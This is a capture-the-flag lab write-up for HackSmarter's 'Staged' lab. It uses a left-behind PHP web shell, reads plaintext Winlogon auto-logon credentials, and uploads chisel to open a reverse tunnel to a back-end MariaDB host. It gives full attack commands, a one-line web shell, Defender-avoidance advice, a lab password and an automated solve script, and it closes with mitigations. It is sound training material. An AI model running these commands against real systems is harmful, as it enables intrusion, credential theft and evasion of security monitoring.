# Hacksmarter Staged By Syntropy Security

## Executive Summary

Staged is a medium-difficulty HackSmarter lab that starts with a web shell another operator left behind and ends with an API token read from a database on a separate host. The web tier is a Windows Server 2022 machine running XAMPP (Apache 2.4.58 and PHP 8.0.30). The database tier is Ubuntu 22.04 running MariaDB 10.6.22. Kali cannot reach MariaDB directly, but the Windows host can, so the solve uses a chisel reverse tunnel to expose the database on `127.0.0.1:13306`.

The chain is straightforward: confirm the web shell, recover the Winlogon auto-logon credentials with `reg query`, upload and launch chisel, then query `hacksmarter_db.final_config` through the tunnel for the `admin_api_token`. Windows Defender is enabled on the web tier, so the walkthrough avoids credential-dumping and privilege-escalation binaries and relies on built-in Windows tools plus a Go tunneler. The included `boot2root.py` automates the same path.

## Background

The lab brief says another operator already exploited a file upload and left a PHP web shell at `/hacksmarter/shell.php`. That removes the initial discovery step and lets us focus on what the foothold can reach. The application is a single unauthenticated upload form. `upload.php` keeps the original filename, performs no extension or MIME validation, and writes into `uploads/` inside the web root. Apache executes PHP from that directory, so any uploaded PHP file becomes command execution as the Apache service account.

The Windows host also has auto-logon configured. Windows stores those credentials in plaintext under the Winlogon registry key, which can be read with a built-in command. The database host only accepts connections from the web tier, which is why the tunnel has to be initiated from Windows rather than from Kali.

## 1. The Lay of the Land

Two hosts do the real work. `web.hacksmarter` is the Windows Server 2022 box running XAMPP; `sqlsrv.hacksmarter` is the Ubuntu host running MariaDB. The lab notes also include a domain controller entry, but the solve never touches it. Only the web and database entries matter.

Pin the hostnames using the IPs from your session. They change whenever the lab resets.

**Kali:**

```bash
# Add the lab hostnames using the IPs YOUR session hands out (they change on reset)
sudo tee -a /etc/hosts >/dev/null <<'EOF'
10.1.219.131  web.hacksmarter
10.1.73.73    sqlsrv.hacksmarter
10.0.16.241   DC01.hacksmarter.local
EOF
```

**Kali:**

```bash
# Confirm both hosts resolve before going further
getent hosts web.hacksmarter sqlsrv.hacksmarter
```

## 2. Recon

Scan the web tier's common service ports.

**Kali:**

```bash
# Fingerprint the web tier's common service ports
nmap -sC -sV -p 80,443,3389,5985 web.hacksmarter
```

**Output (Kali, trimmed to the port summary):**

<pre>
80/tcp   open  http          Apache httpd 2.4.58 ((Win64) OpenSSL/3.1.3 PHP/8.0.30)
443/tcp  open  ssl/http      Apache httpd 2.4.58 ((Win64) OpenSSL/3.1.3 PHP/8.0.30)
3389/tcp open  ms-wbt-server Microsoft Terminal Services
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0
</pre>

The scan identifies Windows Server 2022, an Apache/PHP stack, RDP, and WinRM. The site root is the default XAMPP dashboard. The application is one directory deeper.

**Browser:** open `http://web.hacksmarter/hacksmarter/`. The page is titled File Upload and contains a file picker and one submit button. That is the entire application.

<p align="center">
  <img src="images/01-recon-web.png" width="941" alt="The File Upload app at http://web.hacksmarter/hacksmarter/">
  <br>
  <sub><i>Browser: the whole application is one unauthenticated upload form.</i></sub>
</p>

The directory contains `index.html`, `upload.php`, `shell.php`, and an `uploads/` folder. The upload handler is the entry point.

**Source (web.hacksmarter, `C:\xampp\htdocs\hacksmarter\upload.php`, excerpt):**

```php
<?php
$target_dir = "uploads/";
$target_file = $target_dir . basename($_FILES["fileToUpload"]["name"]);
$uploadOk = 1;

// *** VULNERABILITY: No checks on file type, extension, or content ***

if (move_uploaded_file($_FILES["fileToUpload"]["tmp_name"], $target_file)) {
```

The vulnerability is an unrestricted file upload that leads to remote code execution. `upload.php` takes whatever arrives in `fileToUpload`, keeps the original filename, and moves it into `uploads/`. There is no extension allowlist, no MIME check, and no content inspection. Because `uploads/` is inside the web root and Apache executes `.php` files there, an uploaded PHP file is both stored and executed as the Apache service account.

The previous operator used that to leave a 30-byte shell containing `<?php system($_GET['cmd']); ?>`. The lab leaves it in place, so the next step is to use it.

## 3. Foothold

Driving the shell with `curl` works, but repeating the URL encoding for spaces, quotes, and Windows backslashes is tedious. Define one helper on Kali.

**Kali:**

```bash
# Define wcmd once: sends one Windows command through the shell and prints the response
wcmd() { curl -sG 'http://web.hacksmarter/hacksmarter/shell.php' --data-urlencode "cmd=$1"; }
```

`--data-urlencode` handles the encoding, so `wcmd` accepts the whole Windows command as one argument. Wrap commands that contain double quotes in single quotes.

**Kali to web shell:**

```bash
# Ask the web shell which account Apache runs as
wcmd whoami
```

**Output (Kali to web shell):**

<pre>
ec2amaz-ibnmck4\j.smith
</pre>

<p align="center">
  <img src="images/02-webshell-rce.png" width="503" alt="wcmd whoami returning ec2amaz-ibnmck4\j.smith">
  <br>
  <sub><i>Kali to web shell: code execution as j.smith, the Apache service account.</i></sub>
</p>

We have command execution as `j.smith`, the account running XAMPP. It is not an administrator, but a service account with command execution can usually read more than it should.

> [!WARNING]
> Windows Defender is enabled on this host. Credential-dumping frameworks and potato-style privilege-escalation binaries are heavily signatured and will be quarantined when they touch disk. This walkthrough does not need them. The next credential is stored in the registry in plaintext, and built-in commands can read it.

Auto-logon is configured on this host, and Windows stores those credentials under the Winlogon registry key. `reg query` is a signed Microsoft administrative utility asking a normal registry question, so there is nothing for Defender to signature.

**Kali to web shell:**

```bash
# Read the auto-logon username from the Winlogon key
wcmd 'reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultUserName'
```

**Output (Kali to web shell):**

<pre>
HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon
    DefaultUserName    REG_SZ    p.richardson
</pre>

**Kali to web shell:**

```bash
# Read the matching plaintext password from the same key
wcmd 'reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultPassword'
```

**Output (Kali to web shell):**

<pre>
HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon
    DefaultPassword    REG_SZ    ^^CThacker66
</pre>

<p align="center">
  <img src="images/03-winlogon-creds.png" width="946" alt="Two reg query commands returning p.richardson and ^^CThacker66">
  <br>
  <sub><i>Kali to web shell: two built-in registry reads, no AV alerts, one plaintext password.</i></sub>
</p>

**Defender.** The workaround is to use the operating system's own tools. `reg.exe` and PowerShell are already on the box and already allowed to run; reading the Winlogon key looks like routine administration. Later we upload chisel, a Go tunneler with no known-bad signature. The chain stays living-off-the-land, so Defender never gets a binary worth flagging.

**Password notes.** The stored password is `^^CThacker66`, and both carets are part of it. `^CThacker66` and `CThacker66` both return `ERROR 1045 (28000): Access denied` from MariaDB. The caret is `cmd.exe`'s escape character, so the value has to survive PHP `system()`, `cmd.exe`, and the MySQL client. Keep both carets and single-quote the password on Kali.

**Passwords.txt.** The web root contains `C:\xampp\passwords.txt`, which advertises the stock XAMPP MySQL account with user `root` and no password. It is a red herring. That file describes a local XAMPP install, not the hardened MariaDB on `sqlsrv.hacksmarter`, and `root` with an empty password is denied there.

**Kali to web shell:**

```bash
# Check the stock XAMPP passwords.txt, which advertises MySQL root with no password
wcmd 'type C:\xampp\passwords.txt'
```

**Output (Kali to web shell, trimmed):**

<pre>
### XAMPP Default Passwords ###

1) MySQL (phpMyAdmin):

   User: root
   Password:
   (means no password!)
</pre>

## 4. Pivot

Try to reach the database directly from Kali.

**Kali:**

```bash
# Check whether Kali can reach MariaDB on sqlsrv.hacksmarter directly
nmap -p 3306 sqlsrv.hacksmarter
```

**Output (Kali):**

<pre>
PORT     STATE    SERVICE
3306/tcp filtered mysql
</pre>

The host answers pings, but TCP 3306 is filtered. The web tier and the database tier sit on different segments, and the database only accepts connections from the web tier. That rules out a local port-forward from Kali: Kali cannot route to `sqlsrv.hacksmarter:3306`, so there is nothing for Kali to forward to. The Windows host is the only machine that can reach the database, which means the connection has to originate there.

That is the case for a chisel reverse port-forward:

- Kali runs `chisel server -p 8080 --reverse` and acts as the relay.
- The Windows client dials out to `Kali:8080`, which is outbound traffic the web tier allows.
- `R:13306:sqlsrv.hacksmarter:3306` asks the Kali server to listen on `127.0.0.1:13306` and pipe each connection back down the client's already-open session to `sqlsrv.hacksmarter:3306`.

In chisel syntax, `R:` is a remote listener. `L:` would listen on the client. The listener lives on Kali, but the dial happens on Windows.

<p align="center">
  <img src="images/04-reverse-tunnel.png" width="1107" alt="Diagram of the chisel reverse tunnel: Windows dials out to Kali, then connects to MariaDB, while Kali listens on 127.0.0.1:13306">
  <br>
  <sub><i>Kali and the web tier: Windows originates both connections, and Kali only exposes a local listener.</i></sub>
</p>

### Chisel Delivery

Note the callback IP. The VPN IP changes between sessions, so take it from your own `tun0`.

**Kali:**

```bash
# Print tun0 on one line and note the IP for the Windows client callback
ip -4 -br addr show tun0
```

**Output (Kali, yours will differ):**

<pre>
tun0             UP             10.200.147.174/16
</pre>

Everywhere `10.200.147.174` appears below, substitute your own `tun0` IP.

**Kali:**

```bash
# Download the chisel v1.13.1 Windows client zip onto Kali
curl -sL -o chisel.zip https://github.com/jpillora/chisel/releases/download/v1.13.1/chisel_1.13.1_windows_amd64.zip
```

**Kali:**

```bash
# Extract chisel.exe from the zip
unzip -o chisel.zip chisel.exe
```

**Kali:**

```bash
# Push chisel.exe through the vulnerable upload form
curl -s -F 'fileToUpload=@chisel.exe' http://web.hacksmarter/hacksmarter/upload.php
```

**Output (Kali):**

<pre>
The file chisel.exe has been successfully uploaded.&lt;br&gt;Access it here: /hacksmarter/uploads/chisel.exe
</pre>

It lands at `C:\xampp\htdocs\hacksmarter\uploads\chisel.exe`.

> [!NOTE]
> If you re-upload after a tunnel is already running, Windows will refuse to overwrite the executing `chisel.exe` and return `Failed to open stream: Resource temporarily unavailable`. Either skip the upload because the file is already in place, or kill the old client first with `wcmd 'taskkill /F /IM chisel.exe'`.

### Tunnel Setup

Open a dedicated terminal on Kali and start the server. Leave it running.

**Kali:**

```bash
# Start the chisel relay on Kali; leave this terminal open
chisel server -p 8080 --reverse
```

**Output (Kali, timestamps trimmed; your fingerprint will differ):**

<pre>
server: Reverse tunnelling enabled
server: Fingerprint 2Q3NW61K7q80lOXa+dKfvpvJFzhtsf7X5ZsK5fCpEpg=
server: Listening on http://0.0.0.0:8080
</pre>

From the terminal where `wcmd` is defined, launch the Windows client hidden in the background. stdout and stderr are redirected into `uploads/` so they can be read later.

**Kali to web shell:**

```bash
# Launch the Windows client via the web shell (replace 10.200.147.174 with your tun0 IP)
wcmd "powershell -NoP -Command \"Start-Process 'C:\xampp\htdocs\hacksmarter\uploads\chisel.exe' -ArgumentList 'client','10.200.147.174:8080','R:13306:sqlsrv.hacksmarter:3306' -RedirectStandardOutput 'C:\xampp\htdocs\hacksmarter\uploads\cout.log' -RedirectStandardError 'C:\xampp\htdocs\hacksmarter\uploads\cerr.log' -WindowStyle Hidden\""
```

`Start-Process -WindowStyle Hidden` plus the redirects keeps the client off the console and leaves logs that can be read through the shell. The HTTP request may hang or time out while the PHP shell waits on the spawned process. That is expected. Do not trust the HTTP response; verify the tunnel.

**Kali:**

```bash
# Verify that Kali now has a local listener on 13306
ss -tlnp | grep 13306
```

**Output (Kali):**

<pre>
LISTEN 0      4096                             *:13306            *:*    users:(("chisel",pid=72224,fd=7))
</pre>

**Kali to web shell:**

```bash
# Read the Windows client log to confirm the outbound dial succeeded
wcmd 'type C:\xampp\htdocs\hacksmarter\uploads\cerr.log'
```

**Output (Kali to web shell):**

<pre>
2026/12/21 21:58:23 client: Connecting to ws://10.200.147.174:8080
2026/12/21 21:58:30 client: Connected (Latency 561.8983ms)
</pre>

<p align="center">
  <img src="images/05-tunnel-proof.png" width="1028" alt="ss showing chisel listening on 13306 and the Windows client log showing Connecting and Connected">
  <br>
  <sub><i>Kali: both halves of the proof, a local listener on 13306 and a successful outbound dial from Windows.</i></sub>
</p>

If it is not listening, read `cerr.log` through the shell. A wrong `tun0` IP shows up immediately as a connection error.

> [!TIP]
> If chisel is blocked in your environment, the concept matters more than the binary: you need a tunnel where the target originates the connection. Sliver's SOCKS5 proxy (`socks5 start`) combined with `proxychains` is a common alternative. The rest of the chain does not change.

## 5. Database

With the tunnel up, `127.0.0.1:13306` on Kali is MariaDB on `sqlsrv.hacksmarter`. Query the configuration table.

**Kali:**

```bash
# Query final_config through the tunnel (both carets belong to the password)
mysql --skip-ssl -h 127.0.0.1 -P 13306 -u p.richardson -p'^^CThacker66' -t -e 'SELECT * FROM hacksmarter_db.final_config;'
```

**Output (Kali, real token redacted):**

<pre>
+----+-----------------+----------------------------------------+
| id | key_name        | key_value                              |
+----+-----------------+----------------------------------------+
|  1 | admin_api_token | &lt;ADMIN_API_TOKEN_REDACTED&gt;             |
|  2 | system_status   | Operational                            |
+----+-----------------+----------------------------------------+
</pre>

The token is `admin_api_token = <ADMIN_API_TOKEN_REDACTED>`.

<p align="center">
  <img src="images/06-mariadb-flag.png" width="780" alt="mysql -t output showing admin_api_token with the value redacted">
  <br>
  <sub><i>Kali: -t gives the aligned table, and the live token is redacted in this writeup.</i></sub>
</p>

Two client flags matter here. `--skip-ssl` is required because modern MySQL clients negotiate TLS by default, and this MariaDB build does not offer it. Without the flag the query fails with:

**Output (Kali, same query without `--skip-ssl`):**

<pre>
ERROR 2026 (HY000): TLS/SSL error: SSL is required, but the server does not support it
</pre>

`--skip-ssl` tells the client not to attempt TLS negotiation. On MySQL 8 clients the equivalent switch is `--ssl-mode=DISABLED`. The `-t` flag requests the ASCII table layout shown above. Without it, mysql returns tab-separated columns.

The carets survive because of the quotes. `-p'^^CThacker66'` is single-quoted on Kali, so the shell passes both carets untouched to mysql. Drop a caret and the server returns `ERROR 1045 (28000): Access denied`.

## 6. Defensive Takeaways

| Weakness | Mitigation |
|---|---|
| Unrestricted upload: `upload.php` calls `move_uploaded_file()` with no checks | Enforce an extension allowlist, validate MIME and magic bytes, rename files, store uploads outside the web root, and disable `system()`, `exec()`, and `shell_exec()` in `php.ini` |
| Plaintext Winlogon `DefaultPassword` | Avoid auto-logon, use gMSA or LAPS-managed accounts, audit the Winlogon key for clear-text credentials, and restrict who can read it |
| Web tier can reach both the database and the internet | Use a least-privilege service account for Apache, segment the database so only application hosts reach 3306, and filter outbound traffic |
| Defender treated as the only endpoint control | Signature-only detection misses living-off-the-land binaries. Add behavioral alerting for `Start-Process` from a web service, new listeners, and uploaded executables, and enforce AppLocker or WDAC |
| MariaDB without TLS and a shared credential | Enable TLS on the database, give the web application its own least-privilege database user, and rotate credentials after a suspected compromise |
| Unauthenticated chisel relay | If chisel is used legitimately, serve it over TLS with `--auth`, and alert on long-lived outbound WebSocket sessions |

## 7. Automated Solve

`boot2root.py` performs the full chain on its own and prints a `[1/4]` to `[4/4]` progress trail with a final flag box. It covers the same four stages as the manual walkthrough:

1. Recon: checks `tun0`, the web shell, the web root, and the `passwords.txt` red herring.
2. Winlogon: runs `reg query` through the shell and extracts the credentials. PowerShell is only a fallback.
3. Reverse tunnel: uploads `chisel.exe` if needed, starts or reuses `chisel server -p 8080 --reverse`, launches the Windows client with `R:13306:sqlsrv.hacksmarter:3306`, and verifies `127.0.0.1:13306`.
4. Database: queries `hacksmarter_db.final_config` through the tunnel and prints the live flag. The flag is never hardcoded; it is read from the database on every run.

> [!IMPORTANT]
> Update `/etc/hosts` yourself first. The script never edits it and never asks for `sudo`. Add the lab hostnames by hand using your session's IPs, as shown in section 1. If `web.hacksmarter` does not resolve, the script stops during preflight and prints the exact lines it needs. `web.hacksmarter` is required on Kali. `sqlsrv.hacksmarter` is resolved by the Windows client, so on Kali it is only a convenience for your own checks.

Requirements: Kali with `curl`, `python3`, and the VPN up. chisel for Linux and the Windows client are downloaded automatically (v1.13.1) if missing. If PyMySQL is absent, the script tries `pip install --user pymysql` and falls back to the `mysql` CLI.

**Kali:**

```bash
# Run the complete boot-to-root solve (resumes by skipping stages whose out/ file exists)
python3 boot2root.py
```

**Kali:**

```bash
# Wipe out/ and replay all four stages from a clean slate
python3 boot2root.py --reset
```

**Output (Kali, abridged, live flag redacted):**

<pre>
  Boot2root By SyntropySec.  |  HackSmarter Staged
  --------------------------------------------------------------------

[1/4] Reconnaissance
      - whoami        ec2amaz-ibnmck4\j.smith
      - evidence      out/step1_recon.txt

[2/4] Winlogon credentials
      - username      p.richardson
      - password      ^^CThacker66  (both carets are part of it)
      - evidence      out/step2_creds.txt

[3/4] Reverse tunnel (chisel)
      - tunnel        127.0.0.1:13306 -&gt; sqlsrv.hacksmarter:3306  (via 10.200.147.174:8080)
      - evidence      out/step3_tunnel.txt

[4/4] Database - hacksmarter_db.final_config
      - flag          &lt;ADMIN_API_TOKEN_REDACTED&gt;
      - evidence      out/step4_flag.txt

  +--------------------------------------------------------------+
  |                        FLAG CAPTURED                         |
  +--------------------------------------------------------------+
  |                  &lt;ADMIN_API_TOKEN_REDACTED&gt;                  |
  +--------------------------------------------------------------+
  evidence: out/step4_flag.txt - gg, Staged is solved.
</pre>

Each stage writes an evidence file under `out/`: `step1_recon.txt`, `step2_creds.txt`, `step3_tunnel.txt`, and `step4_flag.txt`. `out/` is gitignored, so the live flag stays on your machine. A stage is skipped whenever its output already exists, and `--reset` clears `out/` to replay everything.

The manual path is still the part worth learning. The script just automates the decisions you have already made.
